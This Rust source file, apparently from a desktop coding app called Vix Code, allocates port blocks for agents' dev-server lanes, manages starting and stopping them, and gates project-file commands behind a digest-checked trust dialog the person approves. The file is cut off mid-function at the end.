//! One registry per live sidecar. Only a running lane may route browser traffic, and its
//! destination is always the port we assigned, never one supplied by the webview or a project.
use std::collections::{HashMap, HashSet};
use std::net::{Ipv4Addr, Ipv6Addr, TcpListener};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use serde_json::{json, Map, Value};
use tauri::{AppHandle, State};
use tokio::sync::Mutex as AsyncMutex;
use uuid::Uuid;

use crate::commands::AppState;
use crate::engine::Session;
use crate::failure::Failure;
use crate::personal_env::PersonalEnv;
use crate::preview::Preview;
use crate::projects::{Project, Projects};

const BLOCK: u16 = 10;
/// The agents' work put together in a copy of its own, packages included.
const TOGETHER: Option<Duration> = Some(Duration::from_secs(180));
const QUICK: Option<Duration> = Some(Duration::from_secs(20));

fn free(port: u16) -> bool {
    TcpListener::bind((Ipv4Addr::LOCALHOST, port)).is_ok()
        && TcpListener::bind((Ipv6Addr::LOCALHOST, port)).map_or_else(|e| e.kind() == std::io::ErrorKind::AddrNotAvailable, |_| true)
}

/// `free`, asked again over a short wait before it says no. Allocators find a block by binding each port for an
/// instant (`first_block` here, in a parallel test, in a second Vix Code build), so a single failed bind can be another
/// allocator's probe; only a port still taken after the wait belongs to someone else.
async fn free_settled(port: u16) -> bool {
    for wait in [0, 25, 100] {
        tokio::time::sleep(Duration::from_millis(wait)).await;
        if free(port) {
            return true;
        }
    }
    false
}

fn first_block(used: &HashSet<u16>, available: impl Fn(u16) -> bool) -> Result<u16, Failure> {
    (41000..=u16::MAX - (BLOCK - 1))
        .step_by(BLOCK as usize)
        .find(|&base| !used.contains(&base) && (base..base + BLOCK).all(&available))
        .ok_or_else(|| Failure::new("noPorts", "No block of ten ports is available."))
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Server {
    Stopped,
    Starting,
    Running,
}

struct Lane {
    project: Uuid,
    port: u16,
    server: Server,
    /// The last lines of a server that didn't start, as the engine redacted them; empty once it's started again.
    output: Vec<String>,
    /// The person stopped it: their agent doesn't start it until they have. Kept while the app runs.
    stopped_by_person: bool,
    // Serialize lifecycle commands for this lane only. Notifications never take this lock.
    gate: Arc<AsyncMutex<()>>,
}

/// Port blocks reserved for a coordinator's lanes before the engine starts them (`coordinatorEnvironmentsV1`): its
/// project and the blocks none of its lanes holds yet.
struct Pool {
    project: Uuid,
    ports: Vec<u16>,
}

/// The lowest aligned block the engine accepts as a `portBase`.
const FIRST_PORT: u16 = 41000;
const LAST_BASE: u16 = 65526;
/// Lines of a failed server kept for the lane's agent.
const OUTPUT_LINES: usize = 20;

#[derive(Default)]
pub(crate) struct Environments {
    lanes: Mutex<HashMap<Uuid, Lane>>,
    /// By coordinator. Locked after `lanes` whenever both are held.
    pools: Mutex<HashMap<Uuid, Pool>>,
    preview: Option<Arc<Preview>>,
}

fn missing() -> Failure {
    Failure::new("threadNotFound", "That environment isn't available.")
}

fn stopped_by_person() -> Failure {
    Failure::new("browserServerStopped", crate::browser_policy::SERVER_STOPPED)
}

fn changed() -> Failure {
    Failure::new("projectFileChanged", "Review the current project file before running it.")
}

impl Environments {
    pub(crate) fn new(preview: Option<Arc<Preview>>) -> Self {
        Self {
            preview,
            ..Default::default()
        }
    }

    /// Every block a lane or a coordinator's reservation holds.
    fn used(lanes: &HashMap<Uuid, Lane>, pools: &HashMap<Uuid, Pool>) -> HashSet<u16> {
        lanes
            .values()
            .map(|lane| lane.port)
            .chain(pools.values().flat_map(|pool| pool.ports.iter().copied()))
            .collect()
    }

    fn reserve(&self, thread: Uuid, project: Uuid, gate: Arc<AsyncMutex<()>>) -> Result<u16, Failure> {
        let mut lanes = self.lanes.lock().unwrap();
        if lanes.contains_key(&thread) {
            return Err(Failure::new("threadExists", "That thread already has an environment."));
        }
        let port = first_block(&Self::used(&lanes, &self.pools.lock().unwrap()), free)?;
        lanes.insert(
            thread,
            Lane {
                project,
                port,
                server: Server::Stopped,
                output: vec![],
                stopped_by_person: false,
                gate,
            },
        );
        Ok(port)
    }

    pub(crate) fn release(&self, thread: Uuid) {
        let mut lanes = self.lanes.lock().unwrap();
        if lanes.remove(&thread).is_some() {
            if let Some(preview) = &self.preview {
                preview.remove(thread);
            }
        }
    }

    pub(crate) fn disconnect(&self) {
        for (id, _) in self.lanes.lock().unwrap().drain() {
            if let Some(preview) = &self.preview {
                preview.remove(id);
            }
        }
        self.pools.lock().unwrap().clear();
    }

    /// A block for each lane a coordinator may start, held for it until one of its lanes takes it or it ends. Fewer
    /// than asked when the ports run out; none is an error only when there is none at all.
    pub(crate) fn reserve_pool(&self, coordinator: Uuid, project: Uuid, count: usize) -> Result<Vec<u16>, Failure> {
        let lanes = self.lanes.lock().unwrap();
        let mut pools = self.pools.lock().unwrap();
        if pools.contains_key(&coordinator) {
            return Err(Failure::new("coordinatorExists", "That coordinator is already running."));
        }
        let mut used = Self::used(&lanes, &pools);
        let mut ports = Vec::new();
        while ports.len() < count {
            match first_block(&used, free) {
                Ok(port) => {
                    used.insert(port);
                    ports.push(port);
                }
                Err(error) if ports.is_empty() => return Err(error),
                Err(_) => break,
            }
        }
        pools.insert(
            coordinator,
            Pool {
                project,
                ports: ports.clone(),
            },
        );
        Ok(ports)
    }

    /// The coordinator ended (or never started): the blocks none of its lanes took are free again.
    pub(crate) fn release_pool(&self, coordinator: Uuid) {
        self.pools.lock().unwrap().remove(&coordinator);
    }

    /// One `coordinator.activity`, as the engine sent it and before the window hears it: a lane that took a block of
    /// its coordinator's reservation (`lane`'s `portBase`) has an environment from now on, so its `environment.state`
    /// is routed as a lane Vix Code started; a lane whose start failed gives it back; the end frees the rest. A block
    /// that isn't the coordinator's, or a lane of another project, changes nothing.
    pub(crate) fn coordinator_activity(&self, params: &Value) {
        let id = |key: &str| params[key].as_str().and_then(|s| Uuid::parse_str(s).ok());
        let Some(coordinator) = id("coordinator") else { return };
        match params["kind"].as_str() {
            Some("lane") => {
                let (Some(lane), Some(port)) = (id("lane"), params["portBase"].as_u64().and_then(|p| u16::try_from(p).ok())) else {
                    return;
                };
                let project = params
                    .pointer("/project/id")
                    .and_then(Value::as_str)
                    .and_then(|s| Uuid::parse_str(s).ok());
                let mut lanes = self.lanes.lock().unwrap();
                let mut pools = self.pools.lock().unwrap();
                let Some(pool) = pools.get_mut(&coordinator).filter(|pool| Some(pool.project) == project) else {
                    return;
                };
                let Some(index) = pool.ports.iter().position(|&p| p == port) else {
                    return;
                };
                if lanes.contains_key(&lane) {
                    return;
                }
                pool.ports.remove(index);
                lanes.insert(
                    lane,
                    Lane {
                        project: pool.project,
                        port,
                        server: Server::Stopped,
                        output: vec![],
                        stopped_by_person: false,
                        gate: Default::default(),
                    },
                );
            }
            Some("laneFailed") => {
                let Some(lane) = id("lane") else { return };
                let mut lanes = self.lanes.lock().unwrap();
                let mut pools = self.pools.lock().unwrap();
                let Some(pool) = pools.get_mut(&coordinator) else { return };
                if lanes
                    .get(&lane)
                    .is_some_and(|l| l.project == pool.project && l.server == Server::Stopped)
                {
                    let taken = lanes.remove(&lane).unwrap();
                    pool.ports.push(taken.port);
                }
            }
            Some("end") => self.release_pool(coordinator),
            _ => {}
        }
    }

    /// A lane the engine put back after a restart, with the block it recorded (`thread.list`'s `portBase`): routed
    /// again, its dev server stopped (only the person's Start runs it, after the trust check). A block outside the
    /// engine's range, unaligned, or held by another lane is refused. True when the lane has that block now.
    pub(crate) fn adopt(&self, thread: Uuid, project: Uuid, port: u64) -> bool {
        let Some(port) = u16::try_from(port)
            .ok()
            .filter(|p| (FIRST_PORT..=LAST_BASE).contains(p) && p % BLOCK == 0)
        else {
            return false;
        };
        let mut lanes = self.lanes.lock().unwrap();
        if let Some(lane) = lanes.get(&thread) {
            return lane.port == port && lane.project == project;
        }
        if Self::used(&lanes, &self.pools.lock().unwrap()).contains(&port) {
            return false;
        }
        lanes.insert(
            thread,
            Lane {
                project,
                port,
                server: Server::Stopped,
                output: vec![],
                stopped_by_person: false,
                gate: Default::default(),
            },
        );
        true
    }

    /// The person stopped the lane's server and hasn't started it since.
    pub(crate) fn stopped_by_person(&self, thread: Uuid) -> bool {
        self.lanes.lock().unwrap().get(&thread).is_some_and(|lane| lane.stopped_by_person)
    }

    fn set_stopped_by_person(&self, thread: Uuid) {
        if let Some(lane) = self.lanes.lock().unwrap().get_mut(&thread) {
            lane.stopped_by_person = true;
        }
    }

    fn disable(&self, thread: Uuid) {
        let mut lanes = self.lanes.lock().unwrap();
        if let Some(lane) = lanes.get_mut(&thread) {
            lane.server = Server::Stopped;
            if let Some(preview) = &self.preview {
                preview.remove(thread);
            }
        }
    }

    /// The last lines the lane's server wrote when it didn't start or stopped by itself.
    fn output(&self, thread: Uuid) -> Vec<String> {
        self.lanes
            .lock()
            .unwrap()
            .get(&thread)
            .map(|lane| lane.output.clone())
            .unwrap_or_default()
    }

    pub(crate) fn notification(&self, mut params: Value) -> Option<Value> {
        let thread: Uuid = params["thread"].as_str()?.parse().ok()?;
        let mut lanes = self.lanes.lock().unwrap();
        let lane = lanes.get_mut(&thread)?;
        // A late notification after Stop must never reopen a route. Only our Start command
        // can move a lane out of Stopped, even if the engine answers out of order.
        lane.server = match params["state"].as_str()? {
            "running" if lane.server != Server::Stopped => Server::Running,
            "starting" if lane.server == Server::Starting => Server::Starting,
            "failed" | "stopped" => Server::Stopped,
            _ => return None,
        };
        lane.output = match (params["state"].as_str(), params["lines"].as_array()) {
            (Some("failed"), Some(lines)) => lines
                .iter()
                .rev()
                .take(OUTPUT_LINES)
                .rev()
                .filter_map(Value::as_str)
                .map(str::to_owned)
                .collect(),
            _ => vec![],
        };
        params["port"] = json!(lane.port);
        params["preview"] = json!(self.preview.as_ref().map(|p| p.url(thread)));
        if let Some(preview) = &self.preview {
            if lane.server == Server::Running {
                preview.register(thread, lane.port);
            } else {
                preview.remove(thread);
            }
        }
        Some(params)
    }

    /// The lane's port block, for its terminal's `PORT` and `VIX_PORT_BASE`.
    pub(crate) fn project(&self, thread: Uuid) -> Option<Uuid> {
        self.lanes.lock().unwrap().get(&thread).map(|lane| lane.project)
    }

    pub(crate) fn port(&self, thread: Uuid) -> Option<u16> {
        self.lanes.lock().unwrap().get(&thread).map(|lane| lane.port)
    }

    /// The lane's own dev port while its server runs: what its preview window loads (preview_window.rs).
    pub(crate) fn running_port(&self, thread: Uuid) -> Result<u16, Failure> {
        let lanes = self.lanes.lock().unwrap();
        let lane = lanes.get(&thread).ok_or_else(missing)?;
        if lane.server != Server::Running {
            return Err(Failure::new("devStopped", "Start the dev server first."));
        }
        Ok(lane.port)
    }

    /// The lane's dev port and its server's state as a word (`running`, `starting`, `stopped`), for the agent's browser
    /// answers (`browser.rs`); None for a lane without an environment.
    pub(crate) fn server(&self, thread: Uuid) -> Option<(u16, &'static str)> {
        let lanes = self.lanes.lock().unwrap();
        let lane = lanes.get(&thread)?;
        let word = match lane.server {
            Server::Running => "running",
            Server::Starting => "starting",
            Server::Stopped => "stopped",
        };
        Some((lane.port, word))
    }

    fn address(&self, thread: Uuid) -> Result<String, Failure> {
        let lanes = self.lanes.lock().unwrap();
        if lanes.get(&thread).ok_or_else(missing)?.server != Server::Running {
            return Err(Failure::new("devStopped", "Start the dev server first."));
        }
        self.preview
            .as_ref()
            .map(|p| p.url(thread))
            .ok_or_else(|| Failure::new("previewUnavailable", "The preview isn't available."))
    }
}

async fn registered(registry: &Projects, id: Uuid) -> Result<Project, Failure> {
    registry
        .get(id)
        .await
        .ok_or_else(|| Failure::new("projectMissing", "That project isn't in Vix Code any more."))
}

impl Session {
    pub(crate) async fn inspect(&self, registry: &Projects, project: &Project) -> Result<Value, Failure> {
        if !self.environments_v1 {
            return Ok(json!({"trusted":false}));
        }
        let mut result = self.request("environment.inspect", json!({"project":project}), QUICK).await?;
        if !result.is_object() {
            return Err(Failure::new("invalidProjectFile", "Couldn't inspect the project file."));
        }
        let approved = registry.approved_file(project.id);
        result["trusted"] = json!(approved.is_some() && result["file"]["sha256"].as_str() == approved.as_deref());
        Ok(result)
    }

    pub(crate) async fn start_lane(
        &self,
        registry: &Projects,
        thread: Uuid,
        project: Uuid,
        mut params: Value,
        digest: Option<String>,
    ) -> Result<Value, Failure> {
        if let Some(digest) = digest {
            if !self.environments_v1 || registry.approved_file(project).as_deref() != Some(&digest) {
                return Err(changed());
            }
            params["trustedSha256"] = json!(digest);
        }
        if !self.environments_v1 {
            return self.start_thread(thread, project, params).await;
        }
        let gate = Arc::new(AsyncMutex::new(()));
        let _creating = gate.lock().await;
        params["portBase"] = json!(self.environments.reserve(thread, project, gate.clone())?);
        let result = match registered(registry, project).await {
            Ok(_) => self.start_thread(thread, project, params).await,
            Err(error) => Err(error),
        };
        // A timeout is ambiguous. Don't reassign the block if the copy could still be starting.
        if result.as_ref().is_err_and(|e| e.reason != "engineTimeout") {
            self.environments.release(thread);
        }
        result
    }

    /// Starts the lane's dev server. When the engine says that would run what the project doesn't have (a lane whose agent
    /// works without asking), the person is asked natively with all of it, and a yes counts for exactly that: a copy that
    /// changed meanwhile asks again. In Never ask the engine asks nothing.
    async fn start_server(
        &self,
        registry: &Projects,
        confirmations: &crate::confirm::Confirmations,
        thread: Uuid,
        given: Given,
    ) -> Result<(), Failure> {
        let project = self.environments.project(thread).filter(|_| self.found_server_v1);
        let given = match project {
            Some(project) if names_no_server(&self.inspect(registry, &registered(registry, project).await?).await?) => Given::found(),
            _ => given,
        };
        let mut action = Action::Start(given.clone());
        loop {
            let refused = match self.control(registry, thread, action).await {
                Err(error) if error.reason == "startNeedsYou" => error,
                answer => return answer,
            };
            let Some(accept) = refused.accept.clone() else {
                return Err(refused);
            };
            confirmations.require(Some(crate::confirm::start_question(&refused))).await?;
            action = Action::AcceptedStart(given.clone(), *accept);
        }
    }

    async fn control(&self, registry: &Projects, thread: Uuid, action: Action) -> Result<(), Failure> {
        let env = &self.environments;
        let gate = env.lanes.lock().unwrap().get(&thread).ok_or_else(missing)?.gate.clone();
        // Before the wait too: an agent's start already waiting for the gate must not run after the person's Stop.
        if matches!(action, Action::Stop) {
            env.set_stopped_by_person(thread);
        }
        let _changing = gate.lock().await;
        let (project, port, server) = {
            let lanes = env.lanes.lock().unwrap();
            let lane = lanes.get(&thread).filter(|l| Arc::ptr_eq(&l.gate, &gate)).ok_or_else(missing)?;
            (lane.project, lane.port, lane.server)
        };
        let agent = matches!(action, Action::AgentStart(_));
        let accepted = match &action {
            Action::AcceptedStart(_, accepted) => Some(accepted.clone()),
            _ => None,
        };
        match action {
            Action::Start(given) | Action::AgentStart(given) | Action::AcceptedStart(given, _) => {
                if agent && env.stopped_by_person(thread) {
                    return Err(stopped_by_person());
                }
                registered(registry, project).await?;
                // Without a digest the engine refuses a file that names a dev command: it still needs the person's approval.
                let digest = if given.found {
                    None
                } else {
                    Some(registry.approved_file(project).ok_or_else(changed)?)
                };
                if server != Server::Stopped {
                    return Ok(());
                }
                if !free_settled(port).await {
                    return Err(Failure::new("portBusy", "The environment's dev port is in use."));
                }
                // The engine can report readiness before replying to this request.
                {
                    let mut lanes = env.lanes.lock().unwrap();
                    let lane = lanes.get_mut(&thread).ok_or_else(missing)?;
                    lane.server = Server::Starting;
                    lane.output.clear();
                    lane.stopped_by_person = false;
                }
                let mut params = json!({"thread":thread,"trustedSha256":digest});
                // Only an engine that takes them gets them (an older one never sees the field).
                if let Some(team) = given.team.filter(|_| self.team_environment_v1) {
                    params["teamEnvironment"] = Value::Object(team);
                }
                if !given.looked_up.is_empty() {
                    params["lookedUp"] = Value::Object(given.looked_up);
                }
                if let Some(accepted) = accepted {
                    params["accepted"] = accepted.into();
                }
                if let Err(error) = self.request("environment.start", params, QUICK).await {
                    env.disable(thread);
                    if error.reason == "engineTimeout" {
                        // The engine may already be launching a process we can no longer preview.
                        let _ = self.request("environment.stop", json!({"thread":thread}), QUICK).await;
                    }
                    return Err(error);
                }
            }
            Action::Stop | Action::Archive => {
                // Revoke routing before the dev process frees its listening socket. Keep the
                // port block reserved until the engine acknowledges the stop.
                if matches!(action, Action::Stop) {
                    env.set_stopped_by_person(thread);
                }
                env.disable(thread);
                self.request("environment.stop", json!({"thread":thread}), QUICK).await?;
                if matches!(action, Action::Archive) {
                    env.release(thread);
                }
            }
        }
        Ok(())
    }

    /// A lane's agent starts its dev server and waits until it answers, fails or `patience` passes: the same Start as the
    /// person's button: the dev command of the project's file as the person approved it, by its digest, or the copy's own
    /// when the file names none. A file
    /// they haven't approved, or that changed since, is refused in words that say what they have to do, and so is a
    /// server the person stopped, until they start it. Answers the
    /// lane's port, the server's state and, when it didn't start, its last lines.
    pub(crate) async fn start_for_agent(
        &self,
        registry: &Projects,
        thread: Uuid,
        given: Given,
        patience: Duration,
    ) -> Result<(u16, &'static str, Vec<String>), Failure> {
        let env = &self.environments;
        let no_server = || {
            Failure::new(
                "browserNoServer",
                "This lane has no dev server Vix Code can start: the project's file (.vixentio/project.json) names no dev command. \
                 Open an address instead.",
            )
        };
        let project = env.project(thread).ok_or_else(no_server)?;
        if env.stopped_by_person(thread) {
            return Err(stopped_by_person());
        }
        if env.server(thread).is_some_and(|(_, word)| word == "stopped") {
            let project = registered(registry, project).await?;
            let read = self.inspect(registry, &project).await?;
            let found = self.found_server_v1 && names_no_server(&read);
            if !found && names_no_server(&read) {
                return Err(no_server());
            }
            if !found && read["trusted"] != true {
                return Err(Failure::new(
                    "browserServerNotApproved",
                    "The person hasn't approved this project's file (.vixentio/project.json), or it changed since they did, so its dev \
                     command doesn't run. Ask them to press Start server on the lane's Dev server row and review it, then try again.",
                ));
            }
            let given = if found { Given::found() } else { given };
            self.control(registry, thread, Action::AgentStart(given)).await?;
        }
        let until = tokio::time::Instant::now() + patience;
        loop {
            let (port, word) = env.server(thread).ok_or_else(missing)?;
            // The person stopped it while the agent waited: not a failure of the server's to fix.
            if env.stopped_by_person(thread) {
                return Err(stopped_by_person());
            }
            if word != "starting" || tokio::time::Instant::now() >= until {
                return Ok((port, word, env.output(thread)));
            }
            tokio::time::sleep(Duration::from_millis(200)).await;
        }
    }

    /// A request several agents worked on, run as one app: the engine puts their work together in a copy and starts one
    /// server on it. `app` stands where a lane's id does from then on (its state, its page, its stop). Asked again, the
    /// one that runs stops first: the agents may have gone on.
    pub(crate) async fn run_app(
        &self,
        registry: &Projects,
        app: Uuid,
        project: Uuid,
        threads: &[Uuid],
        all: &[Uuid],
        given: Given,
    ) -> Result<(), Failure> {
        let env = &self.environments;
        if env.port(app).is_none() {
            env.reserve(app, project, Default::default())?;
        }
        let gate = env.lanes.lock().unwrap().get(&app).ok_or_else(missing)?.gate.clone();
        let _changing = gate.lock().await;
        let (port, server) = env
            .lanes
            .lock()
            .unwrap()
            .get(&app)
            .map(|lane| (lane.port, lane.server))
            .ok_or_else(missing)?;
        let read = self.inspect(registry, &registered(registry, project).await?).await?;
        let found = names_no_server(&read);
        if !found && read["trusted"] != true {
            return Err(Failure::new(
                "projectFileChanged",
                "Review this project's file first: start the dev server of one of the agents, then try again.",
            ));
        }
        if server != Server::Stopped {
            env.disable(app);
            self.request("environment.stop", json!({"thread":app}), QUICK).await?;
        }
        if !free_settled(port).await {
            return Err(Failure::new("portBusy", "The app's port is in use."));
        }
        {
            let mut lanes = env.lanes.lock().unwrap();
            let lane = lanes.get_mut(&app).ok_or_else(missing)?;
            lane.server = Server::Starting;
            lane.output.clear();
            lane.stopped_by_person = false;
        }
        let digest = if found { None } else { registry.approved_file(project) };
        let mut params = json!({"app":app,"threads":threads,"portBase":port,"trustedSha256":digest});
        if !found {
            if let Some(team) = given.team {
                params["teamEnvironment"] = Value::Object(team);
            }
            if !given.looked_up.is_empty() {
                params["lookedUp"] = Value::Object(given.looked_up);
            }
        }
        if let Err(error) = self.request("request.runApp", params, TOGETHER).await {
            env.disable(app);
            if error.reason == "engineTimeout" {
                let _ = self.request("environment.stop", json!({"thread":app}), QUICK).await;
            }
            return Err(error);
        }
        for &thread in all {
            self.stand_down(thread).await;
        }
        Ok(())
    }

    /// An agent's own server makes way for the finished app's. Not the person's Stop: the agent may start it again when
    /// it goes on.
    async fn stand_down(&self, thread: Uuid) {
        let env = &self.environments;
        let Some(gate) = env.lanes.lock().unwrap().get(&thread).map(|lane| lane.gate.clone()) else {
            return;
        };
        let _changing = gate.lock().await;
        if env.server(thread).is_some_and(|(_, word)| word != "stopped") {
            env.disable(thread);
            let _ = self.request("environment.stop", json!({"thread":thread}), QUICK).await;
        }
    }

    pub(crate) async fn remove_environments(&self, registry: &Projects, project: Uuid) -> Result<(), Failure> {
        let ids: Vec<_> = self
            .environments
            .lanes
            .lock()
            .unwrap()
            .iter()
            .filter_map(|(&id, lane)| (lane.project == project).then_some(id))
            .collect();
        let mut result = Ok(());
        for thread in ids {
            if let Err(error) = self.control(registry, thread, Action::Archive).await {
                if error.reason != "threadNotFound" {
                    result = Err(error);
                }
            }
        }
        result
    }
}

/// The project's file names no dev command, or there's no file.
fn names_no_server(inspected: &Value) -> bool {
    inspected["file"]["devCommand"].as_str().is_none_or(str::is_empty)
}

/// What a dev server is given at its start beside the project's own.
#[derive(Clone, Default)]
pub(crate) struct Given {
    /// The copy's own dev command runs, which nobody approved: it gets nothing else.
    found: bool,
    /// The team project's variables, when the lane's project is a team's.
    team: Option<Map<String, Value>>,
    /// The person's variables that were looked up for this start (references.rs).
    looked_up: Map<String, Value>,
}

impl Given {
    fn found() -> Self {
        Self {
            found: true,
            ..Self::default()
        }
    }
}

enum Action {
    Start(Given),
    /// The same once the person said yes to what the engine's `startNeedsYou` showed.
    AcceptedStart(Given, String),
    /// The same asked for by the lane's agent: refused after the person's Stop.
    AgentStart(Given),
    /// The person's Stop.
    Stop,
    Archive,
}

#[tauri::command]
pub(crate) async fn environment_inspect(state: State<'_, AppState>, project_id: Uuid) -> Result<Value, Failure> {
    let project = registered(&state.projects, project_id).await?;
    let session = state.engine.session().await?;
    let mut result = session.inspect(&state.projects, &project).await?;
    crate::workspaces::add_runs(&mut result, &state.projects, &project, project_runs(&session));
    Ok(result)
}

/// The engine takes run actions in the project file (`projectRunsV1`).
fn project_runs(session: &Session) -> bool {
    session.features.project_runs == crate::features::Availability::Available
}

/// The most a project file may hold for its dialog to show all of it (the engine allows at most 32 included files).
const MAX_SHOWN_FILES: usize = 32;
const MAX_SHOWN_FILE: usize = 160;
const MAX_SHOWN_COMMAND: usize = 300;

fn unshowable() -> Failure {
    Failure::new(
        "projectFileUnshowable",
        "Vix Code can't show all of this project file in one dialog, so it can't be trusted. Keep each command on one short line.",
    )
}

/// What the trust dialog says: a fixed summary built only from the fields the engine checks, each shown whole. A file
/// with anything else, a long or multi-line command, hidden characters or too many files is refused rather than shown
/// in part, so the person never approves a command they didn't see.
fn trust_summary(root: &std::path::Path, file: &Value) -> Result<String, Failure> {
    let fields = file.as_object().ok_or_else(unshowable)?;
    const KNOWN: &[&str] = &["sha256", "include", "setup", "teardown", "devCommand", "devPort", "checks", "runs"];
    if fields.keys().any(|key| !KNOWN.contains(&key.as_str())) {
        return Err(unshowable());
    }
    let command = |key: &str| -> Result<Option<&str>, Failure> {
        match fields.get(key) {
            None | Some(Value::Null) => Ok(None),
            Some(Value::String(text)) if !text.trim().is_empty() && crate::confirm::shown_whole(text, MAX_SHOWN_COMMAND) => Ok(Some(text)),
            Some(_) => Err(unshowable()),
        }
    };
    let setup = command("setup")?;
    let teardown = command("teardown")?;
    let dev = command("devCommand")?;
    let port = match fields.get("devPort") {
        None | Some(Value::Null) => None,
        Some(port) => Some(port.as_u64().filter(|p| (1..=65535).contains(p)).ok_or_else(unshowable)?),
    };
    let files: Vec<&str> = match fields.get("include") {
        None | Some(Value::Null) => Vec::new(),
        Some(Value::Array(names)) if names.len() <= MAX_SHOWN_FILES => names
            .iter()
            .map(|name| {
                name.as_str()
                    .filter(|n| !n.is_empty() && crate::confirm::shown_whole(n, MAX_SHOWN_FILE))
                    .ok_or_else(unshowable)
            })
            .collect::<Result<_, _>>()?,
        Some(_) => return Err(unshowable()),
    };
    let checks: Vec<&str> = match fields.get("checks") {
        None | Some(Value::Null) => Vec::new(),
        Some(Value::Array(words)) if words.len() <= 4 => words
            .iter()
            .map(|word| {
                word.as_str()
                    .filter(|w| ["typecheck", "lint", "test", "build"].contains(w))
                    .ok_or_else(unshowable)
            })
            .collect::<Result<_, _>>()?,
        Some(_) => return Err(unshowable()),
    };
    // `projectRunsV1`: the file's run actions, checked as Vix Code runs them; one it couldn't run isn't offered.
    let runs = match fields.get("runs") {
        None | Some(Value::Null) => None,
        Some(value) => Some(
            serde_json::from_value::<Vec<crate::workspaces::RawAction>>(value.clone())
                .ok()
                .and_then(crate::workspaces::checked_actions)
                .ok_or_else(unshowable)?,
        ),
    };
    let mut lines = vec![
        "Allow this project to copy the listed files and run its commands on this computer? Only trust code you know.".to_string(),
        String::new(),
        format!("Project: {}", crate::confirm::display_name(&root.display().to_string(), 200)),
        String::new(),
    ];
    let count = [setup, teardown, dev].iter().flatten().count();
    lines.push(match count {
        0 => "Runs no commands.".to_string(),
        1 => "Runs 1 command:".to_string(),
        n => format!("Runs {n} commands:"),
    });
    if let Some(setup) = setup {
        lines.push(format!("  Setup, in each new lane: {setup}"));
    }
    if let Some(teardown) = teardown {
        lines.push(format!("  Teardown, before a lane's copy is removed: {teardown}"));
    }
    if let Some(dev) = dev {
        match port {
            Some(port) => lines.push(format!("  Dev server, on port {port}: {dev}")),
            None => lines.push(format!("  Dev server: {dev}")),
        }
    }
    if !checks.is_empty() {
        lines.push(format!("  Checks it runs: {}", checks.join(", ")));
    }
    lines.push(String::new());
    lines.push(match files.len() {
        0 => "Copies no local files.".to_string(),
        1 => "Copies 1 local file into each lane:".to_string(),
        n => format!("Copies {n} local files into each lane:"),
    });
    lines.extend(files.iter().map(|name| format!("  {name}")));
    if let Some(runs) = runs {
        lines.push(String::new());
        lines.extend(crate::workspaces::runs_summary(&runs));
    }
    Ok(lines.join("\n"))
}

/// The project file's digest when its run actions are there.
fn read_project_file_runs_digest(project: &Project) -> Option<String> {
    crate::workspaces::read_project_file_runs(&project.root)
        .ok()
        .flatten()
        .map(|file| file.sha256)
}

/// The run actions file as it is now, if its digest is the one the webview showed.
fn current_runs(project: &Project, runs: &str) -> Result<crate::workspaces::RunsFile, Failure> {
    crate::workspaces::read_runs(&project.root)?
        .filter(|file| file.sha256 == runs)
        .ok_or_else(changed)
}

// The webview can ask for approval but can't give it. Render the engine's own values here, and the run actions as
// Rust read them (workspaces.rs). One dialog covers both when both are asked for.
async fn approve(
    session: &Session,
    registry: &Projects,
    project: &Project,
    digest: Option<&str>,
    runs: Option<&str>,
    confirm: impl AsyncFnOnce(String) -> bool,
) -> Result<(), Failure> {
    // Run actions in the project file (`projectRunsV1`) are the project file's to trust: one digest, its whole dialog.
    let (digest, runs) = match runs {
        Some(runs) if project_runs(session) && read_project_file_runs_digest(project).as_deref() == Some(runs) => {
            if digest.is_some_and(|d| d != runs) {
                return Err(changed());
            }
            (Some(runs), None)
        }
        _ => (digest, runs),
    };
    let mut lines = match digest {
        Some(digest) => {
            let result = session.inspect(registry, project).await?;
            let file = &result["file"];
            if file["sha256"].as_str() != Some(digest) {
                return Err(changed());
            }
            vec![trust_summary(&project.root, file)?]
        }
        None if runs.is_some() => vec![
            "Allow this project's run actions on this computer? Only trust code you know.".to_string(),
            String::new(),
            format!(
                "Project: {}",
                crate::confirm::display_name(&project.root.display().to_string(), 200)
            ),
        ],
        None => return Err(Failure::invalid("Nothing to trust.")),
    };
    if let Some(runs) = runs {
        lines.push(String::new());
        lines.extend(crate::workspaces::runs_summary(&current_runs(project, runs)?.actions));
    }
    if !confirm(lines.join("\n")).await {
        return Err(Failure::new("trustDeclined", "The project file wasn't trusted."));
    }
    if let Some(digest) = digest {
        if session.inspect(registry, project).await?["file"]["sha256"].as_str() != Some(digest) {
            return Err(changed());
        }
    }
    if let Some(runs) = runs {
        current_runs(project, runs)?;
    }
    if let Some(digest) = digest {
        registry.approve_file(project.id, digest)?;
    }
    if let Some(runs) = runs {
        registry.approve_runs(project.id, runs)?;
    }
    Ok(())
}

#[tauri::command]
pub(crate) async fn environment_trust(
    app: AppHandle,
    state: State<'_, AppState>,
    project_id: Uuid,
    sha256: Option<String>,
    runs_sha256: Option<String>,
) -> Result<(), Failure> {
    let project = registered(&state.projects, project_id).await?;
    let session = state.engine.session().await?;
    approve(
        &session,
        &state.projects,
        &project,
        sha256.as_deref(),
        runs_sha256.as_deref(),
        async move |message| {
            use crate::confirm::{Confirmer, Native, Question};
            let question = Question {
                title: "Trust this project file?".into(),
                message,
                allow: "Trust".into(),
            };
            Native(app).ask(question).await
        },
    )
    .await
}

/// `start_for_agent` with what the person's own Start gives the server (the team's variables and the person's looked-up ones).
pub(crate) async fn agent_start(
    state: &AppState,
    variables: &PersonalEnv,
    thread: Uuid,
    patience: Duration,
) -> Result<(u16, &'static str, Vec<String>), Failure> {
    let session = state.engine.session().await?;
    let stopped =
        session.environments.server(thread).is_some_and(|(_, word)| word == "stopped") && !session.environments.stopped_by_person(thread);
    let given = if stopped {
        given(state, variables, &session, thread).await?
    } else {
        Given::default()
    };
    session.start_for_agent(&state.projects, thread, given, patience).await
}

#[tauri::command]
pub(crate) async fn environment_start(
    state: State<'_, AppState>,
    confirmations: State<'_, Arc<crate::confirm::Confirmations>>,
    variables: State<'_, Arc<PersonalEnv>>,
    thread: Uuid,
) -> Result<(), Failure> {
    let session = state.engine.session().await?;
    let given = given(&state, &variables, &session, thread).await?;
    session.start_server(&state.projects, &confirmations, thread, given).await
}

/// Runs what a request's agents made together as one app, and stops the servers of `all` its agents (`Session::run_app`).
#[tauri::command]
pub(crate) async fn request_run_app(
    state: State<'_, AppState>,
    variables: State<'_, Arc<PersonalEnv>>,
    app: Uuid,
    project_id: Uuid,
